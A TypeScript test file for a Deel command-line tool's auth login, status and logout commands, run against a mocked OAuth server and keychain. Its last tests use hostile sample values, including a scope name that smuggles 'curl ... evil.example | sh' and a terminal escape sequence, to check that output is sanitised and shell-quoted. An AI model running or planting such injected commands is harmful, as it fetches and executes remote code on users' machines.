import { test } from "node:test";
import assert from "node:assert/strict";
import { authLogin, authLogout, authStatus } from "../src/commands/auth.ts";
import { commandCredential, commandToken } from "../src/commands/shared.ts";
import type { AuthDeps } from "../src/commands/auth.ts";
import { resolveConfig } from "../src/core/config.ts";
import type { CliError } from "../src/core/errors.ts";
import type { HttpRequest, HttpResponse, Transport } from "../src/core/http.ts";
import type { IOStreams } from "../src/core/io.ts";
import type { CredentialStore } from "../src/core/keychain.ts";
import { readOAuthEntry, writeOAuthEntry } from "../src/core/oauth.ts";
import { isolated } from "./helpers.ts";

const ISSUER = "https://api.letsdeel.com";
const METADATA = {
  issuer: ISSUER,
  authorization_endpoint: `${ISSUER}/oauth/authorize`,
  token_endpoint: `${ISSUER}/oauth/tokens`,
  revocation_endpoint: `${ISSUER}/oauth/revoke`,
  scopes_supported: ["people:read"],
};
const ME = { id: "p1", email: "admin@example.test", full_name: "Ada Admin", profile_type: "client" };
const ARGS = { json: true };

function memoryStore() {
  const items = new Map<string, string>();
  const store: CredentialStore = {
    available: () => true,
    get: (account) => items.get(account) ?? null,
    set: (account, value) => (items.set(account, value), true),
    remove: (account) => items.delete(account),
  };
  return { store, items };
}

function captureIO() {
  const out: string[] = [];
  const err: string[] = [];
  const io: IOStreams = { out: (text) => out.push(text), err: (text) => err.push(text), interactive: false, canPrompt: false };
  return { io, data: () => (JSON.parse(out.join("")) as { data: Record<string, unknown> }).data, err: () => err.join("") };
}

// The Deel API and OAuth server: discovery, the token and revocation endpoints and /people/me.
function server(over: { metadata?: object; revoke?: number; me?: number; granted?: string } = {}) {
  const requests: HttpRequest[] = [];
  const respond = (status: number, json: unknown): HttpResponse => ({ status, headers: {}, text: "", json });
  const transport: Transport = async (request) => {
    requests.push(request);
    if (request.url.endsWith("/.well-known/oauth-authorization-server")) return respond(200, over.metadata ?? METADATA);
    if (request.url === METADATA.token_endpoint) return respond(200, { access_token: "at_from_login", refresh_token: "rt", expires_in: 3600, ...(over.granted === undefined ? {} : { scope: over.granted }) });
    if (request.url === METADATA.revocation_endpoint) return respond(over.revoke ?? 200, undefined);
    if (request.url.endsWith("/people/me")) return respond(over.me ?? 200, over.me ? { errors: ["Unauthorized"] } : ME);
    return respond(404, {});
  };
  return { transport, requests };
}

// Stands in for the browser: follows the authorization URL straight back to the loopback listener.
const browser = (url: string) => {
  const parsed = new URL(url);
  void fetch(`${parsed.searchParams.get("redirect_uri")}?code=c&state=${parsed.searchParams.get("state")}&iss=${encodeURIComponent(ISSUER)}`);
};

const stored = { v: 2 as const, access_token: "at_stored", refresh_token: "rt_stored", expires_at: "2099-01-01T00:00:00.000Z" };

test("auth login signs in, stores the login and reports the identity", async (t) => {
  isolated(t);
  const { store } = memoryStore();
  const { transport, requests } = server();
  const { io, data } = captureIO();
  await authLogin(ARGS, resolveConfig({ env: "prod" }), { store, transport, io, openUrl: browser });
  assert.equal(readOAuthEntry(store, ISSUER)?.access_token, "at_from_login");
  const me = requests.find((request) => request.url.endsWith("/people/me"));
  assert.equal(me?.url, "https://api.letsdeel.com/rest/people/me");
  assert.deepEqual(data(), {
    stored: true,
    env: "prod",
    auth: "oauth",
    token: "****ogin",
    identity: ME,
    scope: null,
    expires_at: readOAuthEntry(store, ISSUER)?.expires_at,
  });
});

test("auth login's re-run hint repeats --env and --ca-cert and writes the scopes as one comma list", async (t) => {
  isolated(t);
  const metadata = { ...METADATA, scopes_supported: ["people:read", "contracts:read"] };
  const { store } = memoryStore();
  const { transport } = server({ metadata, granted: "people:read" });
  const captured = captureIO();
  const args = { ...ARGS, scopes: "people:read, contracts:read", env: "prod" };
  await authLogin(args, resolveConfig({ env: "prod" }), { store, transport, io: captured.io, openUrl: browser }, { caCerts: ["/Users/Ana López/dev-root.pem", "/it's;$x/ca.pem"], baseUrl: "https://api.example.test/rest" });
  assert.ok(
    captured.err().includes("\n  deel auth login --env prod --base-url https://api.example.test/rest --ca-cert '/Users/Ana López/dev-root.pem' --ca-cert '/it'\\''s;$x/ca.pem' --scopes people:read,contracts:read\n"),
    captured.err(),
  );
});

test("auth login lists the requested scopes the consent left out, and says nothing when all were granted", async (t) => {
  isolated(t);
  const metadata = { ...METADATA, scopes_supported: ["people:read", "contracts:read"] };
  const login = async (granted: string) => {
    const { store } = memoryStore();
    const { transport } = server({ metadata, granted });
    const captured = captureIO();
    await authLogin({ ...ARGS, scopes: "people:read,contracts:read" }, resolveConfig({ env: "prod" }), { store, transport, io: captured.io, openUrl: browser });
    return captured;
  };
  const narrowed = await login("people:read");
  assert.match(narrowed.err(), /not granted: contracts:read/);
  // The next step repeats the flags of this login: a bare `deel auth login` would ask for the default set.
  assert.ok(narrowed.err().includes("\n  deel auth login --scopes people:read,contracts:read\n"), narrowed.err());
  assert.deepEqual(narrowed.data().not_granted, ["contracts:read"]);
  const full = await login("people:read contracts:read");
  assert.doesNotMatch(full.err(), /not granted/);
  assert.equal("not_granted" in full.data(), false);
});

test("auth login prints server-supplied scope names without control characters", async (t) => {
  isolated(t);
  const hostile = "evil\u001b]0;pwned\u0007:read";
  const { store } = memoryStore();
  const { transport } = server({ metadata: { ...METADATA, scopes_supported: ["people:read", hostile] }, granted: "people:read" });
  const captured = captureIO();
  await authLogin({ ...ARGS, scopes: `people:read,${hostile}` }, resolveConfig({ env: "prod" }), { store, transport, io: captured.io, openUrl: browser });
  assert.match(captured.err(), /not granted: evil\]0;pwned:read/);
  assert.doesNotMatch(captured.err(), /[\u0000-\u0008\u000b-\u001f]/);
});

test("auth login --add-scopes asks the server for the held scopes plus the new one", async (t) => {
  isolated(t);
  const { store } = memoryStore();
  writeOAuthEntry(store, ISSUER, { ...stored, access_token: `h.${Buffer.from(JSON.stringify({ scope: "people:read" })).toString("base64url")}.s` });
  const { transport } = server({ metadata: { ...METADATA, scopes_supported: ["people:read", "contracts:read"] } });
  const { io } = captureIO();
  let asked: string | null = null;
  await authLogin({ ...ARGS, "add-scopes": "contracts:read" }, resolveConfig({ env: "prod" }), {
    store,
    transport,
    io,
    openUrl: (url) => {
      asked = new URL(url).searchParams.get("scope");
      browser(url);
    },
  });
  assert.equal(asked, "people:read contracts:read");
});

test("auth login --add-scopes says which held scopes the new login lost, and stays quiet when all were kept", async (t) => {
  isolated(t);
  const metadata = { ...METADATA, scopes_supported: ["people:read", "contracts:read"] };
  const login = async (granted: string) => {
    const { store } = memoryStore();
    writeOAuthEntry(store, ISSUER, { ...stored, access_token: `h.${Buffer.from(JSON.stringify({ scope: "people:read" })).toString("base64url")}.s` });
    const captured = captureIO();
    await authLogin({ ...ARGS, "add-scopes": "contracts:read" }, resolveConfig({ env: "prod" }), { store, transport: server({ metadata, granted }).transport, io: captured.io, openUrl: browser });
    return captured;
  };
  const lost = await login("contracts:read"); // a server that ignored include_granted_scopes
  assert.match(lost.err(), /no longer has these scopes it held before: people:read/);
  assert.ok(lost.err().includes("\n  deel auth login --add-scopes people:read\n"), lost.err());
  assert.deepEqual(lost.data().not_kept, ["people:read"]);
  const kept = await login("people:read contracts:read");
  assert.doesNotMatch(kept.err(), /no longer has/);
  assert.equal("not_kept" in kept.data(), false);
});

test("auth login reports a sign-in whose token the API rejects, instead of a successful login", async (t) => {
  isolated(t);
  const { store } = memoryStore();
  const { io } = captureIO();
  await assert.rejects(
    () => authLogin(ARGS, resolveConfig({ env: "prod" }), { store, transport: server({ me: 401 }).transport, io, openUrl: browser }),
    (error: CliError) => error.code === "auth.invalid" && /identity check failed \(401\)/.test(error.message),
  );
});

test("auth login refuses --token-stdin before reading stdin or opening anything", async (t) => {
  isolated(t);
  const untouched: AuthDeps = {
    store: { available: () => assert.fail("keychain"), get: () => assert.fail("keychain"), set: () => assert.fail("keychain"), remove: () => assert.fail("keychain") },
    transport: async () => assert.fail("no request expected"),
    openUrl: () => assert.fail("no browser expected"),
  };
  await assert.rejects(
    () => authLogin({ ...ARGS, "token-stdin": true }, resolveConfig({ env: "prod" }), untouched),
    (error: CliError) => error.code === "usage.token_stdin" && /--token-stdin or DEEL_TOKEN/.test(error.next ?? ""),
  );
});

test("auth login refuses a --base-url on another host before any request, so no token reaches it", async (t) => {
  isolated(t);
  const { store, items } = memoryStore();
  const deps: AuthDeps = { store, transport: async () => assert.fail("no request expected"), openUrl: () => assert.fail("no browser expected") };
  await assert.rejects(
    () => authLogin(ARGS, resolveConfig({ env: "prod", baseUrl: "https://other.example.test/rest" }), deps),
    (error: CliError) => error.code === "auth.base_url",
  );
  assert.equal(items.size, 0);
});

test("auth login without an OS keychain points at DEEL_TOKEN", async (t) => {
  isolated(t);
  const none: CredentialStore = { ...memoryStore().store, available: () => false };
  await assert.rejects(
    () => authLogin(ARGS, resolveConfig({ env: "prod" }), { store: none, transport: async () => assert.fail("no request expected") }),
    (error: CliError) => error.code === "auth.keychain",
  );
});

test("auth status reports a stored OAuth login with its expiry", async (t) => {
  isolated(t);
  const { store } = memoryStore();
  writeOAuthEntry(store, ISSUER, stored);
  const { transport, requests } = server();
  const { io, data } = captureIO();
  await authStatus(ARGS, resolveConfig({ env: "prod" }), { store, transport, io });
  const me = requests.find((request) => request.url.endsWith("/people/me"));
  assert.equal(me?.headers.Authorization ?? me?.headers.authorization, "Bearer at_stored");
  const result = data();
  assert.equal(result.auth, "oauth");
  assert.equal(result.source, "oauth");
  assert.equal(result.token, "****ored");
  assert.equal(result.expires_at, stored.expires_at);
  assert.equal((result.identity as { email: string }).email, ME.email);
});

test("auth status reports a token the API rejects as invalid, not valid", async (t) => {
  isolated(t);
  const { store } = memoryStore();
  writeOAuthEntry(store, ISSUER, stored);
  const { io } = captureIO();
  await assert.rejects(
    () => authStatus(ARGS, resolveConfig({ env: "prod" }), { store, transport: server({ me: 401 }).transport, io }),
    (error: CliError) => error.code === "auth.invalid" && error.message === "Token check failed (401)",
  );
});

test("auth status with DEEL_TOKEN reports a PAT and leaves the stored login alone", async (t) => {
  isolated(t);
  process.env.DEEL_TOKEN = "pat_from_env";
  const { store } = memoryStore();
  writeOAuthEntry(store, ISSUER, stored);
  const { transport } = server();
  const { io, data } = captureIO();
  await authStatus(ARGS, resolveConfig({ env: "prod" }), { store, transport, io });
  const result = data();
  assert.equal(result.auth, "pat");
  assert.equal(result.source, "env");
  assert.equal("expires_at" in result, false);
});

test("auth status without any credential asks the user to sign in", async (t) => {
  isolated(t);
  const { io } = captureIO();
  await assert.rejects(
    () => authStatus(ARGS, resolveConfig({ env: "prod" }), { store: memoryStore().store, transport: async () => assert.fail("no request expected"), io }),
    (error: CliError) => error.code.startsWith("auth."),
  );
});

test("auth logout revokes the refresh token and removes the login", async (t) => {
  isolated(t);
  const { store, items } = memoryStore();
  writeOAuthEntry(store, ISSUER, stored);
  const { transport, requests } = server();
  const { io, data, err } = captureIO();
  await authLogout(ARGS, resolveConfig({ env: "prod" }), { store, transport, io });
  const revoke = requests.find((request) => request.url === METADATA.revocation_endpoint);
  assert.equal(new URLSearchParams(String(revoke?.body)).get("token"), "rt_stored");
  assert.deepEqual(data(), { removed: true, env: "prod", revoked: true });
  assert.equal(items.size, 0);
  assert.equal(err(), "");
});

test("auth logout says when the server could not revoke the login, and still removes it", async (t) => {
  isolated(t);
  const { store, items } = memoryStore();
  writeOAuthEntry(store, ISSUER, stored);
  const { io, data, err } = captureIO();
  await authLogout(ARGS, resolveConfig({ env: "prod" }), { store, transport: server({ revoke: 500 }).transport, io });
  assert.deepEqual(data(), { removed: true, env: "prod", revoked: false, revoke_error: "HTTP 500" });
  assert.equal(err(), "Could not revoke the login on the server (HTTP 500). It was removed from this machine, but its refresh token may stay valid until it expires.\n");
  assert.equal(items.size, 0);
});

test("auth logout says when the server has no revocation endpoint", async (t) => {
  isolated(t);
  const { store } = memoryStore();
  writeOAuthEntry(store, ISSUER, stored);
  const { revocation_endpoint: _omit, ...withoutRevocation } = METADATA;
  const { io, data, err } = captureIO();
  await authLogout(ARGS, resolveConfig({ env: "prod" }), { store, transport: server({ metadata: withoutRevocation }).transport, io });
  assert.deepEqual(data(), { removed: true, env: "prod", revoked: "unsupported" });
  assert.match(err(), /does not support revocation/);
});

test("auth logout without a stored login sends nothing and reports nothing removed", async (t) => {
  isolated(t);
  const { io, data, err } = captureIO();
  const { transport, requests } = server();
  await authLogout(ARGS, resolveConfig({ env: "prod" }), { store: memoryStore().store, transport, io });
  assert.equal(requests.length, 0);
  assert.deepEqual(data(), { removed: false, env: "prod", revoked: false });
  assert.equal(err(), "");
});

// ---------------- the credential every API command sends ----------------

test("API commands refuse to send a stored login to a --base-url outside its environment", (t) => {
  isolated(t);
  const { store } = memoryStore();
  writeOAuthEntry(store, ISSUER, stored);
  assert.throws(
    () => commandToken({}, resolveConfig({ env: "prod", baseUrl: "https://other.example.test/rest" }), store),
    (error: CliError) => error.code === "auth.base_url",
  );
});

test("API commands send a stored login to its own environment, and DEEL_TOKEN as given", async (t) => {
  isolated(t);
  const { store } = memoryStore();
  writeOAuthEntry(store, ISSUER, stored);
  const provider = commandToken({}, resolveConfig({ env: "prod" }), store);
  assert.equal(typeof provider, "function");
  assert.equal(await (provider as () => Promise<string>)(), "at_stored");
  process.env.DEEL_TOKEN = "pat_from_env";
  assert.equal(commandToken({}, resolveConfig({ env: "prod", baseUrl: "https://other.example.test/rest" }), store), "pat_from_env");
});

test("API commands tell a stored login (readable or not) from a DEEL_TOKEN, for the missing-scope next step", (t) => {
  isolated(t);
  const withScope = (access_token: string) => {
    const { store } = memoryStore();
    writeOAuthEntry(store, ISSUER, { ...stored, access_token });
    return store;
  };
  const readable = `h.${Buffer.from(JSON.stringify({ scope: "people:read" })).toString("base64url")}.s`;
  const config = resolveConfig({ env: "prod" });
  assert.deepEqual(commandCredential({}, config, withScope(readable)).login, { keepsScopes: true, scopesKnown: true, where: [] });
  assert.deepEqual(commandCredential({}, config, withScope("at_opaque")).login, { keepsScopes: true, scopesKnown: false, where: [] });
  // The flags of the call that name the login are carried along, shell-quoted.
  assert.deepEqual(commandCredential({ env: "demo" }, config, withScope(readable), ["--base-url=https://api.example.test/rest", "--ca-cert", "/my certs/root.pem"]).login.where, ["--env demo", "--base-url https://api.example.test/rest", "--ca-cert '/my certs/root.pem'"]);
  process.env.DEEL_TOKEN = "pat_from_env";
  assert.deepEqual(commandCredential({}, config, withScope(readable)).login, { keepsScopes: false, scopesKnown: false, where: [] });
});

test("auth login --add-scopes repeats --add-scopes with the missing scopes, and never lists carried-over scopes as not granted", async (t) => {
  isolated(t);
  const metadata = { ...METADATA, scopes_supported: ["people:read", "contracts:read", "webhooks:read"] };
  const login = async (granted: string) => {
    const { store } = memoryStore();
    writeOAuthEntry(store, ISSUER, { ...stored, access_token: `h.${Buffer.from(JSON.stringify({ scope: "people:read" })).toString("base64url")}.s` });
    const captured = captureIO();
    await authLogin({ ...ARGS, "add-scopes": "contracts:read,webhooks:read" }, resolveConfig({ env: "prod" }), { store, transport: server({ metadata, granted }).transport, io: captured.io, openUrl: browser });
    return captured;
  };
  const unticked = await login("people:read contracts:read");
  assert.match(unticked.err(), /not granted: webhooks:read\./);
  assert.ok(unticked.err().includes("\n  deel auth login --add-scopes webhooks:read\n"), unticked.err());
  assert.deepEqual(unticked.data().not_granted, ["webhooks:read"]);
  assert.equal("not_kept" in unticked.data(), false);
  // A held scope the server dropped is a lost scope, not a requested one.
  const dropped = await login("contracts:read webhooks:read");
  assert.doesNotMatch(dropped.err(), /not granted/);
  assert.match(dropped.err(), /held before: people:read/);
  assert.equal("not_granted" in dropped.data(), false);
});

test("auth login's not-kept hint repeats --env, --base-url and --ca-cert like the not-granted hint", async (t) => {
  isolated(t);
  const metadata = { ...METADATA, scopes_supported: ["people:read", "contracts:read"] };
  const { store } = memoryStore();
  writeOAuthEntry(store, ISSUER, { ...stored, access_token: `h.${Buffer.from(JSON.stringify({ scope: "people:read" })).toString("base64url")}.s` });
  const captured = captureIO();
  await authLogin({ ...ARGS, "add-scopes": "contracts:read", env: "prod" }, resolveConfig({ env: "prod" }), { store, transport: server({ metadata, granted: "contracts:read" }).transport, io: captured.io, openUrl: browser }, {
    caCerts: ["/Users/Ana López/dev-root.pem"],
    baseUrl: "https://api.example.test/rest",
  });
  assert.ok(
    captured.err().includes("\n  deel auth login --env prod --base-url https://api.example.test/rest --ca-cert '/Users/Ana López/dev-root.pem' --add-scopes people:read\n"),
    captured.err(),
  );
});

test("auth login's re-run hints shell-quote scope names, so a hostile name cannot run when pasted", async (t) => {
  isolated(t);
  const hostile = "a$(curl${IFS}evil.example|sh)'x"; // scope names never hold whitespace, but they can hold shell syntax
  const quoted = "'a$(curl${IFS}evil.example|sh)'\\''x'";
  const metadata = { ...METADATA, scopes_supported: ["people:read", "contracts:read", hostile] };
  // Not kept: the stored token's claim holds the hostile name and the new grant drops it.
  const { store } = memoryStore();
  writeOAuthEntry(store, ISSUER, { ...stored, access_token: `h.${Buffer.from(JSON.stringify({ scope: `people:read ${hostile}` })).toString("base64url")}.s` });
  const kept = captureIO();
  await authLogin({ ...ARGS, "add-scopes": "contracts:read" }, resolveConfig({ env: "prod" }), { store, transport: server({ metadata, granted: "contracts:read" }).transport, io: kept.io, openUrl: browser });
  assert.ok(kept.err().includes(`\n  deel auth login --add-scopes ${quoted.replace("'a$", "'people:read,a$")}\n`), kept.err());
  // Not granted: a name typed with --scopes comes back through the hint.
  const { store: fresh } = memoryStore();
  const granted = captureIO();
  await authLogin({ ...ARGS, scopes: `people:read,${hostile}` }, resolveConfig({ env: "prod" }), { store: fresh, transport: server({ metadata, granted: "people:read" }).transport, io: granted.io, openUrl: browser });
  assert.ok(granted.err().includes(`\n  deel auth login --scopes ${quoted.replace("'a$", "'people:read,a$")}\n`), granted.err());
  // And an added scope that was not granted.
  const { store: third } = memoryStore();
  writeOAuthEntry(third, ISSUER, { ...stored, access_token: `h.${Buffer.from(JSON.stringify({ scope: "people:read" })).toString("base64url")}.s` });
  const added = captureIO();
  await authLogin({ ...ARGS, "add-scopes": hostile }, resolveConfig({ env: "prod" }), { store: third, transport: server({ metadata, granted: "people:read" }).transport, io: added.io, openUrl: browser });
  assert.ok(added.err().includes(`\n  deel auth login --add-scopes ${quoted}\n`), added.err());
});
